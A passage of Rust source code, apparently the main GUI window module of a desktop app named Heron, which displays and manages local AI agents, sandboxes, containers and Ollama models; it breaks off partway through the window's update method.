//! The window: a wall of cards, each one thing that runs AI or is run by one, in three
//! columns by how far a thing is kept apart from the rest of the PC; above them, the agents
//! that wait on an answer to a question; and beside the wall the view of whatever was clicked.
//! A card's colour says what the thing is doing (`look::Square`); the key at the foot of the
//! wall says which colour says what.
//!
//! A click on the wall only opens or closes a view. What changes something on the PC is
//! done from a view, on purpose: answering an agent, giving an agent a task or telling it
//! more, and ending a program, which asks first.

mod changes_view;
mod history_view;
mod next_key;
#[cfg(test)]
mod pictures;
mod rule_ask;
mod settings_view;
mod tell_view;
mod wall;

pub use history_view::{Sources, Start};

use std::{
    collections::{HashMap, HashSet},
    fs,
    future::Future,
    hash::{DefaultHasher, Hash, Hasher},
    path::PathBuf,
    process::Command,
    thread,
    time::{Duration, SystemTime, UNIX_EPOCH},
};

use heron_core::{
    config::{Budget, Config},
    incus::Rest,
};
use iced::{
    Center, Color, Element, Fill, Length, Padding, Size, Subscription, Task, event,
    futures::channel::{mpsc, oneshot},
    keyboard,
    widget::{
        Column, Row, button, canvas, center, column, combo_box, container, image, mouse_area, opaque, pick_list,
        responsive, row, scrollable, space, stack, text::Wrapping, text_editor, text_input,
    },
    window,
};
use serde_json::{Map, Value, json};

use crate::{
    accepted::{Accepted, Spill},
    awake::Awake,
    change::{self, DockerChange, Edit},
    changes, copy, end,
    folds::{self, Folds},
    form::{self, Answers, Form, Submitted},
    graph,
    harness::Harness,
    history::{Action, History, Item as Happening, Verdict},
    holding,
    look::{self, FIELD_PAD, Mode, ON_VIEW, ON_VIEW_SOFT, Press, Square, Tone, cut, fact, name, title, typed},
    lookout::{self, Update},
    model::{
        self, Ask, Detail, Ending, Gauge, Health, Isolation, Item, Kind, Loaded, Meter, NetworkUse, Prompt, Sight,
        Trace,
    },
    notify::{self, Notice, Watch},
    past, prose,
    samples::{self, Series, Span, Spread},
    sight,
    sources::{ollama, omp, runtimes::Other, tern, workers},
    status, studio,
    switches::{Switch, Switches},
    view::{self, Seen, Want},
    worker::Order,
};

/// Paper left bare around the wall.
const MARGIN: f32 = look::S20;
/// Paper between two columns of the wall, and between two cards in a column.
const GUTTER: f32 = look::S12;
/// Between two sections of the wall, and between the top and the wall.
const SECTION: f32 = look::S32;
/// Room around the words of a card.
const PAD: f32 = look::S16;
/// From the left edge of a card's words to its name: its dash sits in this.
const INDENT: f32 = look::S20;
/// How wide a card's fold control is: its 12 pixel mark with 4 around it.
const FOLD: f32 = look::S20;
/// How tall a row of plates in a card's hollow is: a small line, the plate's own padding, the
/// light along its top, and the room above it.
const PLATES: f32 = look::SMALL_LINE + 2.0 * look::PLATE_PAD[0] + 1.0 + look::S4;
/// How large the app's picture is at the top of the wall.
const ICON: f32 = 32.0;
/// How tall the waves of the panel at the top of the wall are, and how wide a dial is; and
/// both in a window shorter than `SHORT`, where the panel is drawn smaller.
const WAVES: f32 = 132.0;
const DIAL: f32 = 88.0;
const WAVES_SHORT: f32 = 96.0;
const DIAL_SHORT: f32 = 72.0;
const SHORT: f32 = 700.0;
/// Paper around full-window views, and room around their words.
const VIEW_GAP: f32 = look::S12;
const VIEW_PAD: f32 = look::S28;
const VIEW_EDGE: f32 = look::S8;
const BETWEEN: f32 = look::S12;
const BUTTON_PAD: f32 = look::S16;
/// How wide the name of a limit is, before its field.
const LABEL: f32 = look::S16 * 6.0;
/// In a window narrower than this, an open view takes the place of the wall.
const WIDE: f32 = 1150.0;
/// The time a sandbox has left is counted in seconds only for the last two minutes.
const LAST_STRETCH: u64 = 120;
/// How many lines of a console or a log, and how many deeds, a view shows.
const SHOWN: usize = 24;
/// How many folders the view for a new task offers to pick from.
const FOLDERS: usize = 6;
/// What the model picker says for leaving the choice to the program.
const DEFAULT_MODEL: &str = "Its own choice";
/// The ways out of the wall, at its top, and the names of the views they open.
const NEW_TASK: &str = "Give an agent a task";
const STUDIO: &str = "Studio";
const HISTORY: &str = "History";
const SETTINGS: &str = "Settings";
/// How often active Day & Night sync checks the local clock (15 s) or desktop portal (10 s).
const SYNC_CLOCK_MS: u64 = 15_000;
const SYNC_DESKTOP_MS: u64 = 10_000;
/// Studio's living-office step (~3.3 fps), its frames while a sprite walks (~17 fps), and the
/// RPG typewriter tick (~28 fps, only while typing).
const STUDIO_STEP_MS: u64 = 300;
const STUDIO_FRAME_MS: u64 = STUDIO_STEP_MS / studio::sim::FRAMES_PER_STEP as u64;
const STUDIO_TYPE_MS: u64 = 35;
/// What the wall's top line says while the PC is kept awake.
const AWAKE: &str = "keeping the PC awake";
/// The button that has Ollama let go of a model.
const UNLOAD: &str = "Unload";
/// The button that has Ollama load a model again, where it would then go onto a graphics card;
/// the one that accepts a model in the PC's memory as it is; and the one that takes that back.
const RELOAD: &str = "Load it again";
const ACCEPT: &str = "Accept it";
const WARN_AGAIN: &str = "Warn again";
/// Why loading a model of llama.cpp's again would not move it onto the card.
const STARTED_SO: &str = "It was started with this much of it kept off the card (-ngl on its command line): loading \
                          it again would change nothing.";
/// How far what is in use shows at each step of its blink: down to a fifth and back up in
/// 1.6 seconds (the user picked this slow fade over on and off). A step every 200 ms is five
/// redraws a second, well under the three flashes a second a blink must stay below.
const FADE: [f32; 8] = [1.0, 0.8, 0.5, 0.3, 0.2, 0.3, 0.5, 0.8];
const BLINK_MILLIS: u64 = 200;
/// MiB in a GB, as the window counts memory everywhere.
const GB: u64 = 1024;
/// What a snapshot may be called, as the sandbox server takes it, said to a person.
const SNAPSHOT_NAMES: &str =
    "Name it with 1 to 40 lowercase letters, digits or hyphens, not starting with a hyphen, like before-update.";
/// How many entries of a folder the Files part of a sandbox's view lists.
const FILES_SHOWN: usize = 100;

/// What the view beside the wall shows.
#[derive(Clone, PartialEq, Debug)]
pub enum Open {
    /// One thing, by its id or its name. By name it can also be a sandbox that is gone.
    Thing(String),
    /// History: past sessions, what they used, and what agents did in sandboxes. It takes
    /// the whole window.
    History,
    /// Studio: a 1980s Japanese anime studio live CCTV view of active agents. Takes the whole window.
    Studio,
    /// Changes of one agent: its files, diffs, undo, and line comments. Takes the whole window.
    Changes(String),
    /// A task for a new agent, being written.
    NewTask,
    /// User settings: Day & Night sync, alerts & keep-awake, and Heron Studio options.
    Settings,
}

/// One of the limits of a sandbox or a Docker container that its view can change.
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug)]
pub enum Limit {
    Cpus,
    /// In GB.
    Memory,
    /// In GB; it only grows.
    Disk,
    /// How many minutes a sandbox has left before the timer deletes it.
    Minutes,
    /// A Docker container's restart policy.
    Restart,
}

#[derive(Clone)]
pub enum Message {
    Watch(Update),
    View((Want, Seen)),
    Tick,
    Open(Open),
    Close,
    /// Shows another tab of the wall.
    Tab(wall::Tab),
    /// A change to the answer to a question, by the question's key.
    Answering(String, form::Change),
    /// Typing an answer that is written rather than picked, by the question's key.
    Writing(String, text_editor::Action),
    /// Sends the answer to a question. `reply` is set when one click is the whole answer: a
    /// pick, a yes or a no; else it is what has been filled in.
    Answer {
        key: String,
        reply: Option<Map<String, Value>>,
    },
    /// Leaves a question unanswered. OMP and Codex then end the agent's turn; Claude Code and
    /// opencode are told the user said no, and go on without it.
    Decline(String),
    /// How sending an answer went.
    Answered {
        key: String,
        item: String,
        result: Result<(), String>,
    },
    /// What matching a form's answers against their patterns found, off the window's thread.
    Checked {
        key: String,
        checked: form::Checked,
    },
    /// Brings an agent's Tern pane forward.
    ShowInTern {
        item: String,
        pane: u64,
    },
    Folder(String),
    /// Folders suggested in the new-task view, loaded asynchronously.
    Folders(Vec<String>),
    /// The program picked for the new agent.
    Harness(Harness),
    /// The model picked for the new agent; `DEFAULT_MODEL` for the one its program picks.
    Model(String),
    /// The models a harness can use, or why they could not be listed.
    Models(Harness, Result<Vec<String>, String>),
    Task(text_editor::Action),
    Start,
    /// Switches whether a new task in a git project gets its own copy (a git worktree).
    OwnCopy(bool),
    /// Git facts read in the background for the folder typed in the new-task view.
    GitFacts(String, Option<copy::GitFacts>),
    /// Unfinished copies whose agent is gone, shown at the foot of the new-task view.
    Orphans(Vec<copy::Orphan>),
    /// Actions inside the full-window Changes page.
    Changes(changes_view::Act),
    /// Actions inside the full-window Studio view.
    Studio(studio::Act),
    /// Asks whether to bring in, keep the branch of, or throw away an agent's copy.
    Finish {
        item: String,
        copy: Box<copy::Copy>,
        how: copy::Finish,
        task: String,
    },
    FinishNow,
    /// Shows what each changed hook of a copy being finished holds now (`App::hooks_changed`).
    LookAtHooks,
    /// Result of finishing an agent's copy.
    Finished(String, Result<copy::Outcome, String>),
    /// Asks the agent to merge the user's branch into its copy after a conflict.
    AskMerge {
        item: String,
        worker_id: String,
        target: String,
        files: Vec<String>,
    },
    /// The new agent's id and a note when what it changes can only be shown since the last
    /// commit, or why it could not be started.
    Started(Result<(String, Option<String>), String>),
    /// What is being typed to an agent Heron started, by its id.
    Saying(String, String),
    Say(String),
    /// What was said to an agent Heron started that did not reach it: its id, the text, and why.
    Unsaid {
        id: String,
        text: String,
        problem: String,
    },
    Stop(String),
    /// Asks whether to end something in an item's view; `EndNow` ends it, `KeepIt` does not.
    End {
        item: String,
        ending: Ending,
    },
    EndNow,
    KeepIt,
    /// How something done from an item's view went, in words.
    Done(String, Result<String, String>),
    /// Puts the window in another mode, and remembers it (stopping whole-window sync if active).
    Look(Mode),
    /// Changes Day & Night sync or another preference in Settings.
    Settings(crate::settings::Act),
    /// Periodic wake-up while Day & Night sync is running.
    DaySyncTick,
    /// Latest answer from the desktop's light/dark settings portal.
    DesktopMode(Option<Mode>),
    /// Turns a switch at the foot of the wall on or off, and remembers it.
    Switch(Switch),
    /// The window came to the front, or went behind another.
    Focus(bool),
    /// "Open" was clicked on a notification about the item: its view opens, and the window is
    /// asked to come forward.
    Raise(String),
    /// Opens the next agent that needs you (questions first, then waiting or unseen). `bare` is
    /// a plain `n` press, ignored while a view or modal is open so typing is never hijacked.
    NextNeedsYou {
        bare: bool,
    },
    /// Has Ollama let go of one of its models now, from the view of the item.
    Unload {
        item: String,
        model: String,
    },
    /// Has Ollama let go of a model and load it again as it was, reading `context` tokens at
    /// once and kept until `unloads_at`: with room on a graphics card now, it goes there.
    Reload {
        item: String,
        model: String,
        context: u64,
        unloads_at: Option<u64>,
    },
    /// Accepts `percent` of a model in the PC's memory: the window warns of it no longer.
    Accept {
        runtime: String,
        model: String,
        percent: u32,
    },
    /// Takes that back: the window warns of the model again.
    WarnAgain {
        runtime: String,
        model: String,
    },
    /// The next step of the blink of what is in use.
    Blink,
    /// Folds a card away to its dash and name, or opens it again, by the card's fold key.
    Fold(String),
    /// What is typed or picked for one of the limits in the open view.
    Limit(Limit, String),
    /// Asks whether to make the change typed into the open view; `ChangeNow` makes it and
    /// `KeepIt` does not.
    Change,
    ChangeNow,
    /// How a change made from an item's view went, in words.
    Changed(String, Result<String, String>),
    /// Opens a shell in a running machine, by its item, in Tern.
    Shell(String),
    /// What is typed as the name of the next snapshot of the sandbox in the open view.
    SnapshotName(String),
    /// Something to do to a snapshot of the sandbox in the open view: a snapshot is taken at
    /// once; a restore or a delete is asked about first, and `SnapshotNow` does it.
    Snapshot(change::Snapshot),
    SnapshotNow,
    /// How something done to a snapshot went, in words: the item, and what was done.
    Snapshotted(String, change::Snapshot, Result<String, String>),
    /// Stops, starts, pauses or resumes the sandbox in the open view. Stop is asked about first,
    /// and `StopNow` does it.
    Power(change::Power),
    StopNow,
    /// How it went, in words: the item, and what was done.
    Powered(String, Result<String, String>),
    /// Shows a folder of the sandbox in the open view in its Files part, by its path.
    Browse(String),
    /// Opens a file of the sandbox in the open view, read only, by its path; `None` closes it.
    Read(Option<String>),
    /// Copies a file of the sandbox in the open view into Downloads, by its path.
    CopyOut(String),
    /// How the copy went, in words: the item, and where it went.
    Copied(String, Result<String, String>),
    /// Opens the card over the window that shows what holds the memory of a dial; and
    /// closes it again.
    Inspect(Gauge),
    Uninspect,
    /// Picks how far back the panel's waves reach.
    Span(Span),
    /// What the panel draws over a span longer than five minutes, as read from what was
    /// written down, or why it could not be read; and the span it is of.
    Spread(Span, Result<Spread, String>),
    /// Opens a link from what an agent wrote, in the desktop's own program for it.
    Visit(String),
    /// Something on the History page.
    Past(history_view::Act),
    /// What is typed as why under one of Heron's own questions, by the question's key.
    RuleNote(String, String),
    /// Answers one of Heron's own questions, by its key, with the key of the answer picked.
    RuleAnswer {
        key: String,
        choice: String,
    },
    /// Has what is written for an agent in a Tern pane typed into it, by its item's id; the
    /// field is `Saying`'s, under the item's id.
    Tell(String),
    /// What was written for an agent in Tern that was not typed: its item's id, the text, and why.
    Untold {
        item: String,
        text: String,
        problem: String,
    },
    /// Cached `tern::typing` state for a Claude Code agent in Tern, keyed by `(pid, started)`.
    TernTyping((u32, u64), tern::Typing),
    /// Gentle round-robin tick for the Monitor Wall's live Tern pane captures (only active while focused).
    WallFeedTick,
    /// Result of one background `tern capture` for the Monitor Wall.
    WallFeedCaptured {
        pane: u64,
        last_output: Option<u64>,
        lines: Option<Vec<String>>,
    },
}

pub struct App {
    budget: Budget,
    /// `None` until the lookout has looked once.
    sight: Option<Sight>,
    history: History,
    open: Option<Open>,
    /// The tab of the wall that is shown.
    tab: wall::Tab,
    /// What the open view's own sources said last.
    seen: HashMap<Want, Seen>,
    screen: Option<((String, String), image::Handle)>,
    /// The app's own picture, at the top of the wall.
    icon: image::Handle,
    /// The waves of the panel at the top of the wall, as last drawn.
    waves: canvas::Cache,
    now: SystemTime,
    /// Every open question that is a form, read once, by its key; with the answer so far
    /// when the window can give one.
    forms: HashMap<String, (Form, Option<Answers>)>,
    /// Answers that are written rather than picked, by the question's key.
    writings: HashMap<String, text_editor::Content>,
    /// Questions whose answer is on its way.
    sent: HashSet<String>,
    draft: Draft,
    /// The agent that was just started, until it is on the wall.
    starting: Option<String>,
    /// What is being typed to each agent Heron started, by its id.
    sayings: HashMap<String, String>,
    /// What waits on a yes before it is ended: the item whose view asks, and how.
    ending: Option<(String, Ending)>,
    /// How the last thing done from a view went: the item and the words.
    outcome: Option<(String, String)>,
    /// How the last change to what a thing may use went, under its fields: the item and the
    /// words.
    changed: Option<(String, String)>,
    /// What is typed as the name of the next snapshot of the sandbox in the open view.
    snapshot_name: String,
    /// What waits on a yes before it is done to a snapshot: the item whose view asks, and what.
    snapshotting: Option<(String, change::Snapshot)>,
    /// How the last thing done to a snapshot went, under the snapshots: the item and the words.
    snapshotted: Option<(String, String)>,
    /// The sandboxes a snapshot is being taken, restored or deleted in right now: one at a time
    /// each, so a second click or Enter does nothing until the first is done.
    snapshot_busy: HashSet<String>,
    /// The item whose view waits on a yes before its sandbox is stopped.
    stopping: Option<String>,
    /// The sandboxes being stopped, started, paused or resumed right now: one at a time each.
    power_busy: HashSet<String>,
    /// How a sandbox is stopped, started, paused or resumed, and how a file is copied out of
    /// one: `change::power` and `change::copy_out`. Tests put their own here, so that nothing
    /// is done.
    powerer: fn(&str, change::Power) -> anyhow::Result<String>,
    copier: fn(&str, &str) -> anyhow::Result<String>,
    /// The folder the Files part of the open sandbox's view shows, once another than the one
    /// it starts in was picked; and the file open under it.
    folder: Option<String>,
    file: Option<String>,
    /// How the last copy into Downloads went, under the open file: the item and the words.
    copied: Option<(String, String)>,
    /// How a snapshot is taken, restored or deleted, and how a shell is opened:
    /// `change::snapshot` and `change::open_shell`. Tests put their own here, so that nothing
    /// is done.
    snapshotter: fn(&str, &change::Snapshot) -> anyhow::Result<String>,
    shell_opener: fn(&str, &str) -> anyhow::Result<String>,
    /// Light grey or dark.
    mode: Mode,
    /// The switches at the foot of the wall beside the mode's.
    switches: Switches,
    /// How Ollama is told to let go of a model, and to load one again: `ollama::unload` and
    /// `ollama::load`, once the window acts for real. Tests put their own here, so that the
    /// real Ollama keeps its models.
    unloader: fn(&str) -> anyhow::Result<()>,
    loader: fn(&str, u64, Option<u64>) -> anyhow::Result<u32>,
    /// Whether the window is in front of you: notifications wait while it is.
    focused: bool,
    /// What the agents were doing at the last look, which tells what is news.
    watch: Watch,
    /// How a notification is shown and its "Open" waited for: `notify::show`. Tests put their own
    /// here, so that nothing is shown.
    notifier: fn(&Notice) -> anyhow::Result<bool>,
    /// Agents that asked, finished or ended while you were not looking at them; cleared when
    /// their view is opened (or the window regains focus while it is open).
    unseen: HashSet<String>,
    /// Where the window writes `now.json` for Skua (`None` in tests).
    status_file: Option<PathBuf>,
    /// Last summary written to `status_file`, to skip writing when nothing changed.
    last_status: Option<status::Now>,
    /// The lock that keeps the PC from going to sleep while something is in use.
    awake: Awake,
    /// How many steps the blink of what is in use has taken.
    blink: u32,
    /// Which cards are folded.
    folds: Folds,
    /// Which models the user accepted in the PC's memory.
    accepted: Accepted,
    /// What is typed into the limits of the open view, by limit. A limit not typed into shows
    /// what it is now and is not changed.
    typed_limits: HashMap<Limit, String>,
    /// What waits on a yes before it is changed: the item whose view asks, and the change.
    changing: Option<(String, Edit)>,
    /// The dial whose card stands open over the window, showing what holds its memory.
    inspecting: Option<Gauge>,
    /// How far back the panel's waves reach.
    span: Span,
    /// What the panel draws over a span longer than five minutes, once read, and the span it
    /// is of.
    spread: Option<(Span, Result<Spread, String>)>,
    /// The waves over that span, as last drawn: how busy, and how full.
    busy_over: canvas::Cache,
    full_over: canvas::Cache,
    /// How what was written down over a span is read: `samples::read_spread`. Tests put their
    /// own here, so that nothing is read from the real place.
    spreader: fn(u64, SystemTime) -> anyhow::Result<Spread>,
    /// The thing whose view is open, once it has gone from the wall: its id and its name as
    /// last seen. Its view still goes by them.
    vanished: Option<(String, String)>,
    /// The models each harness can use, as far as they have been asked for.
    models: HashMap<Harness, Models>,
    /// How an order reaches the keeper of an agent Heron started, and how a thing is ended:
    /// `workers::order` and `end::end`. Tests put their own here, so that nothing is done.
    keeper: fn(&str, &Order) -> anyhow::Result<()>,
    ender: fn(&Ending) -> anyhow::Result<String>,
    /// What the History page holds: its index, what it shows, the session open on it.
    past: history_view::Page,
    /// How a past session is taken up again in a terminal: `history_view::take_up_again`. Tests put
    /// their own here, so that nothing is started.
    launcher: fn(&past::Session) -> anyhow::Result<String>,
    /// State of the full-window Changes page.
    changes_page: changes_view::Page,
    /// Pending confirmation to finish an agent's copy: `(item id, copy, how, task)`.
    finishing: Option<(String, copy::Copy, copy::Finish, String)>,
    /// What changed in the hooks of the project of the copy being finished (`finishing`), which
    /// it then asks about: `(item id, what changed, whether the user looks at the files)`.
    hooks_changed: Option<(String, crate::git::HooksChanged, bool)>,
    /// Outcome of finishing a copy, shown under "When it is done".
    finished_note: Option<(String, String)>,
    /// Merge conflict left in an agent's copy: `(item id, worker id, target branch, files)`.
    conflict: Option<(String, String, String, Vec<String>)>,
    /// Swappable seams for tests: starting an agent, undoing a file, finishing a copy.
    starter: Starter,
    undoer: fn(&changes::Since, &changes::FileSum) -> anyhow::Result<String>,
    finisher: Finisher,
    /// How the copies no agent works in are found, and every copy's record read:
    /// `copy::sweep` and `copy::records`. Nothing in tests, so that the real ones are never read.
    sweeper: fn() -> Vec<copy::Orphan>,
    copy_records: fn() -> Vec<copy::Copy>,
    /// What is typed as why under each of Heron's own questions, by the question's key.
    rule_notes: HashMap<String, String>,
    /// How an answer reaches whoever asked one of Heron's own questions: `sources::asks::answer`.
    /// Tests put their own here, so that nothing is sent.
    asker: fn(&str, &str, &str, Option<&str>) -> anyhow::Result<()>,
    /// This window's share of the lock that tells Heron's askers a window is open, so that they
    /// show no desktop notice of their own. `None` in tests.
    window_lock: Option<std::fs::File>,
    /// How a reply is typed into an agent's Tern pane: `tern::tell`. Tests put their own here,
    /// so that nothing is typed.
    teller: fn(&tern::Agent, &str) -> anyhow::Result<tern::Told>,
    /// Cached Claude Code typing state keyed by `(pid, started)`, populated asynchronously.
    tern_typing: HashMap<(u32, u64), tern::Typing>,
    /// Claude Code agents whose `tern::typing` probe is currently in flight.
    tern_typing_pending: HashSet<(u32, u64)>,
    /// How `tern::typing` is read for an agent in Tern. Tests put their own here.
    tern_typing_probe: fn(&tern::Agent) -> tern::Typing,
    /// Opens a validated web URL in the desktop browser (`xdg-open`). Tests can swap this.
    visitor: fn(String),
    /// The programs a new task can be given to: those installed.
    programs: Vec<Harness>,
    /// Full-window Studio view state (living office actors, tracking mode, RPG typewriter).
    studio: studio::sim::State,
    /// Day & Night sync preferences (`~/.config/heron/settings`; in-memory only in tests).
    day_night: crate::settings::DayNight,
    /// Last light/dark preference reported by the desktop portal.
    desktop_last: Option<Mode>,
    /// Whether `Mode::save()` writes `~/.config/heron/look` (`false` in tests).
    save_look: bool,
    /// Reads the desktop's light/dark preference (`look::desktop` in production; stub in tests).
    desktop_probe: fn() -> Option<Mode>,
    /// Converts `SystemTime` to local minutes since midnight (swappable in tests).
    clock_minutes: fn(SystemTime) -> u16,
    /// Optional `HERON_STUDIO_TIME=HH:MM` override (for deterministic time-of-day verification shots).
    time_override: Option<u16>,
    /// Throttled, unfocused-paused live Tern terminal capture cache for the Monitor Wall.
    wall_feed: crate::wall_feed::WallFeed,
    /// How a Tern pane is captured for the Monitor Wall (`tern::capture_pane` in production; stub in tests).
    pane_capturer: fn(u64, usize) -> anyhow::Result<Vec<String>>,
    /// Visible agent session files whose one-shot initial peek is currently in flight.
    session_peeks_in_flight: HashSet<String>,
    wall_session_peek: bool,
}

/// Function that starts an agent: its id, and a note when its changes count since the last commit.
type Starter = fn(&str, &str, Harness, Option<&str>, bool) -> anyhow::Result<(String, Option<String>)>;

/// Function that ends an agent and brings in, keeps, or discards its copy.
type Finisher =
    fn(&copy::Copy, copy::Finish, &str, fn(&str, &Order) -> anyhow::Result<()>) -> anyhow::Result<copy::Outcome>;

/// The task for a new agent, while it is written.
struct Draft {
    folder: String,
    harness: Harness,
    /// `None`: the one the harness picks itself.
    model: Option<String>,
    task: text_editor::Content,
    /// Folders to pick from: where agents work now, then the projects changed last.
    folders: Vec<String>,
    /// Whether `folders` is currently being loaded in the background.
    folders_loading: bool,
    /// Whether a new task in a git project gets its own copy (worktree); on by default.
    own_copy: bool,
    /// Git facts of the currently typed folder, read in the background.
    git_facts: Option<(String, Option<copy::GitFacts>)>,
    /// Copies no running agent owns (swept when the task view opens).
    orphans: Vec<copy::Orphan>,
    problem: Option<String>,
    /// Sent off, and not yet known to have started.
    sending: bool,
}

impl Default for Draft {
    fn default() -> Self {
        Self {
            folder: String::new(),
            harness: Harness::default(),
            model: None,
            task: text_editor::Content::default(),
            folders: Vec::new(),
            folders_loading: false,
            own_copy: true,
            git_facts: None,
            orphans: Vec::new(),
            problem: None,
            sending: false,
        }
    }
}

/// The models a harness can use, for the picker of the view for a new task.
enum Models {
    Loading,
    /// `DEFAULT_MODEL` first, then the harness's own list.
    Ready(combo_box::State<ModelName>),
    Failed(String),
}

/// A model's name as the harness lists it: shown `drawable` in the picker and its field, which
/// are Iced's plain text, and sent as it is.
#[derive(Clone, PartialEq, Debug)]
struct ModelName(String);

impl std::fmt::Display for ModelName {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&look::drawable(self.0.as_str()))
    }
}

/// What a thing is doing, in words for its card.
struct Doing {
    words: String,
    /// Work is going on in it right now: the one case that gets the accent.
    at_work: bool,
    /// A second line, and whether it is something typed into a shell.
    note: Option<(String, bool)>,
}

impl App {
    /// `open`: the view that is open from the start; `mode`: the palette it is drawn in.
    pub fn new(open: Option<Open>, mode: Mode) -> Self {
        let budget = Config::load()
            .expect("config.toml is compiled in and checked by the server's start")
            .budget;
        Self {
            budget,
            sight: None,
            history: History::default(),
            open,
            tab: wall::Tab::default(),
            seen: HashMap::new(),
            screen: None,
            icon: image::Handle::from_bytes(include_bytes!("../assets/heron-icon-64.png").as_slice()),
            waves: canvas::Cache::new(),
            now: SystemTime::now(),
            forms: HashMap::new(),
            writings: HashMap::new(),
            sent: HashSet::new(),
            draft: Draft::default(),
            models: HashMap::new(),
            starting: None,
            sayings: HashMap::new(),
            ending: None,
            outcome: None,
            changed: None,
            snapshot_name: String::new(),
            snapshotting: None,
            snapshotted: None,
            snapshot_busy: HashSet::new(),
            stopping: None,
            power_busy: HashSet::new(),
            powerer: change::power,
            copier: change::copy_out,
            folder: None,
            file: None,
            copied: None,
            snapshotter: change::snapshot,
            shell_opener: change::open_shell,
            mode,
            switches: Switches::default(),
            unloader: |_| Ok(()),
            loader: |_, _, _| Ok(0),
            focused: false,
            watch: Watch::default(),
            notifier: |_| Ok(false),
            unseen: HashSet::new(),
            status_file: None,
            last_status: None,
            awake: Awake::default(),
            blink: 0,
            folds: Folds::default(),
            accepted: Accepted::default(),
            typed_limits: HashMap::new(),
            changing: None,
            inspecting: None,
            span: Span::Live,
            spread: None,
            busy_over: canvas::Cache::new(),
            full_over: canvas::Cache::new(),
            spreader: samples::read_spread,
            vanished: None,
            keeper: workers::order,
            ender: end::end,
            past: history_view::Page::default(),
            launcher: history_view::take_up_again,
            changes_page: changes_view::Page::default(),
            finishing: None,
            hooks_changed: None,
            finished_note: None,
            conflict: None,
            starter: workers::start,
            undoer: changes::undo,
            finisher: finish_copy,
            sweeper: Vec::new,
            copy_records: Vec::new,
            rule_notes: HashMap::new(),
            asker: crate::sources::asks::answer,
            window_lock: None,
            teller: tern::tell,
            tern_typing: HashMap::new(),
            tern_typing_pending: HashSet::new(),
            tern_typing_probe: tern::typing,
            visitor: spawn_xdg_open,
            programs: Harness::installed(),
            studio: studio::sim::State::default(),
            day_night: crate::settings::DayNight::default(),
            desktop_last: None,
            save_look: false,
            desktop_probe: || None,
            clock_minutes: crate::settings::local_minutes,
            time_override: None,
            wall_feed: crate::wall_feed::WallFeed::default(),
            pane_capturer: |_, _| Ok(Vec::new()),
            session_peeks_in_flight: HashSet::new(),
            wall_session_peek: false,
        }
    }

    /// The same window, folding the cards `folds` says and warning of no model `accepted` says
    /// the user accepted in the PC's memory, and remembering what is folded or accepted next
    /// where they keep it. Without this, both are kept only while the window is open: tests
    /// use that, so they never write the user's settings.
    pub fn remembering(mut self, folds: Folds, accepted: Accepted) -> Self {
        self.folds = folds;
        self.accepted = accepted;
        self
    }

    /// The same window, telling the desktop when an agent starts to wait for you and keeping the
    /// PC awake while something is in use, as far as `switches` let it, and remembering the
    /// switches where `switches` keeps them; reading the records of agents' copies; and having
    /// Ollama unload and load models. Without this it does none of it for real, and keeps its
    /// switches only while it is open: tests use that, so that they never show a notification,
    /// hold a lock, write the user's settings, read the user's copies or touch the user's Ollama.
    pub fn acting(mut self, switches: Switches) -> Self {
        self.switches = switches;
        self.notifier = notify::show;
        self.unloader = ollama::unload;
        self.loader = ollama::load;
        self.awake = Awake::real();
        self.status_file = status::path();
        self.sweeper = copy::sweep;
        self.copy_records = copy::records;
        self.window_lock = heron_core::asks::window_lock()
            .and_then(|lock| heron_core::asks::hold_window(&lock))
            .ok();
        self.studio = studio::sim::State::load();
        self.save_look = true;
        self.desktop_probe = look::desktop;
        self.time_override = crate::settings::env_override_minutes();
        self.pane_capturer = tern::capture_pane;
        self.wall_session_peek = true;
        self
    }

    /// Attaches loaded Day & Night sync settings and any startup desktop-portal reading.
    pub fn with_day_night(mut self, day_night: crate::settings::DayNight, desktop_last: Option<Mode>) -> Self {
        self.day_night = day_night;
        self.desktop_last = desktop_last;
        self
    }
    pub fn update(&mut self, message: Message) -> Task<Message> {
        let task = match message {
            Message::Look(mode) => {
                self.mode = mode;
                self.persist_look();
                if self.day_night.window_sync {
                    self.day_night.window_sync = false;
                    self.persist_day_night();
                }
                Task::none()
            }
            Message::Settings(act) => self.settings_act(act),
            Message::DaySyncTick => {
                self.now = SystemTime::now();
                if self.day_night.is_window_clock_sync() {
                    self.apply_day_night();
                    Task::none()
                } else if self.focused && self.day_night.is_window_desktop_sync() {
                    // Studio's sky keeps this tick going behind other windows: the desktop is
                    // asked only in front.
                    self.probe_desktop_mode()
                } else {
                    Task::none()
                }
            }
            Message::DesktopMode(pref) => {
                self.desktop_last = pref;
                self.apply_day_night();
                Task::none()
            }
            Message::Switch(switch) => {
                // The switch is turned either way; only the next start would not know.
                if let Err(error) = self.switches.flip(switch) {
                    eprintln!("heron: could not remember the switch: {error}");
                }
                Task::none()
            }
            Message::Focus(focused) => {
                self.focused = focused;
                if focused && let Some(Open::Thing(id)) = &self.open {
                    self.unseen.remove(id);
                }
                let mut tasks = Vec::new();
                if focused && self.day_night.is_window_desktop_sync() {
                    tasks.push(self.probe_desktop_mode());
                }
                if focused {
                    tasks.push(self.maybe_capture_wall_pane());
                }
                Task::batch(tasks)
            }
            Message::WallFeedTick => self.maybe_capture_wall_pane(),
            Message::WallFeedCaptured {
                pane,
                last_output,
                lines,
            } => {
                let is_live = self.things().iter().any(|item| {
                    item.running && matches!(item.detail, Detail::Agent { pane: Some(p), .. } if p == pane)
                });
                self.wall_feed
                    .finish(pane, std::time::Instant::now(), last_output, lines, is_live);
                Task::none()
            }
            Message::Raise(item) => {
                let open = if let Some(index) = item.strip_prefix("card:").and_then(|n| n.parse::<u32>().ok()) {
                    self.inspecting = Some(Gauge::Card(index));
                    Task::none()
                } else if item.is_empty() {
                    Task::none()
                } else {
                    self.unseen.remove(&item);
                    self.update(Message::Open(Open::Thing(item)))
                };
                // On Wayland a window may take the focus only with a token from a click on it,
                // which the notification does not pass on: there `gain_focus` does nothing, and
                // niri marks the window as asking for attention instead (seen 2026-11-23).
                let forward = window::latest().and_then(|id| {
                    Task::batch([
                        window::gain_focus(id),
                        window::request_user_attention(id, Some(window::UserAttention::Informational)),
                    ])
                });
                Task::batch([open, forward])
            }
            Message::NextNeedsYou { bare } => {
                if bare && (self.open.is_some() || self.inspecting.is_some()) {
                    return Task::none();
                }
                let ids: Vec<String> = self.needs_you().into_iter().map(|item| item.id.clone()).collect();
                let current = self.open_thing().map(|item| item.id.as_str());
